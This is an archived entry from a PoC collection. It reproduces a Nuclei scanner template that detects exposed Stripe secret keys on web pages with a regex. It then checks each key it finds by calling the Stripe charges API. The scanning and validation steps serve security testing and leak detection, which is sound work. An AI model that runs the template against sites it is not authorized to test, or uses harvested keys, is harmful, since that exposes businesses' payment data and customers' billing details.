---
title: 'stripe-secret-key: Stripe Secret Key Disclosure'
cve: ''
severity: 高危
type: ''
vendor: ithemes
product: Stripe
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/tokens/stripe/stripe-secret-key.yaml
biupoc_url: https://poc.biu.life/ti/IzqZDOjte-qUTOoNQRIWeuc3QMfd8z_lYiZUnE73RtQKX6pkzkwfYHD0Mk-Y5xnJSs_ks_ECOeiVHWcViCM4Fg
references:
- https://elcazad0r.medium.com/how-i-found-a-stripe-key-disclosure-leading-to-pii-exposure-6e57d5fca9d5
- https://www.gitguardian.com/remediation/stripe-secret-key
- https://support.stripe.com/questions/protecting-against-compromised-api-keys
- https://trufflesecurity.com/blog/the-risks-of-a-leaked-stripe-api-key
- https://infosecwriteups.com/stripe-live-key-exposed-bounty-1000-dc670f2c5d9c
- https://docs.stripe.com/keys
- https://docs.stripe.com/keys-best-practices
- https://www.invicti.com/web-vulnerability-scanner/vulnerabilities/sensitive-data-exposure-stripe-api-key
- https://s4e.io/tools/stripe-secret-key-token-exposure-detection-scanner
- https://docs.gitlab.com/user/application_security/dast/browser/checks/798.111/
---

# stripe-secret-key: Stripe Secret Key Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/IzqZDOjte-qUTOoNQRIWeuc3QMfd8z_lYiZUnE73RtQKX6pkzkwfYHD0Mk-Y5xnJSs_ks_ECOeiVHWcViCM4Fg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Stripe
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: stripe-secret-key

info:
  name: Stripe Secret Key Disclosure
  author: Ice3man
  severity: high
  reference:
    - https://stripe.com/docs/keys
  metadata:
    max-request: 2
    verified: true
    vendor: ithemes
    product: stripe
  tags: exposure,token,stripe,vuln,third-party

flow: http(1) && http(2)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: regex
        part: body
        name: token
        regex:
          - 'sk_(?:live|test)_[0-9a-zA-Z]{24}'
        internal: true

  - raw:
      - |
        @Host: https://api.stripe.com:443
        GET /v1/charges?limit=1 HTTP/1.1
        Host: api.stripe.com
        Authorization: Bearer {{token}}

    disable-path-automerge: true
    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'contains(body, "billing_details") && contains(body, "balance_transaction")'
        condition: and

    extractors:
      - type: dsl
        dsl:
          - token
# digest: 4a0a00473045022100da6d6ad22a29532ffa93f097b62febbd0aa6bdd6fb27a42d7154d0ea39bd2f32022020dd1384e500d9b2f166d08ad3150d6099d9ca70a4bea9a2c0bc7abe4ff1625e:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_stripe-secret-key-stripe-secret-key-disclosure.yaml`](../../pocs/2025/2025_stripe-secret-key-stripe-secret-key-disclosure.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/tokens/stripe/stripe-secret-key.yaml
- https://elcazad0r.medium.com/how-i-found-a-stripe-key-disclosure-leading-to-pii-exposure-6e57d5fca9d5
- https://www.gitguardian.com/remediation/stripe-secret-key
- https://support.stripe.com/questions/protecting-against-compromised-api-keys
- https://trufflesecurity.com/blog/the-risks-of-a-leaked-stripe-api-key
- https://infosecwriteups.com/stripe-live-key-exposed-bounty-1000-dc670f2c5d9c
- https://docs.stripe.com/keys
- https://docs.stripe.com/keys-best-practices
- https://www.invicti.com/web-vulnerability-scanner/vulnerabilities/sensitive-data-exposure-stripe-api-key
- https://s4e.io/tools/stripe-secret-key-token-exposure-detection-scanner
- https://docs.gitlab.com/user/application_security/dast/browser/checks/798.111/
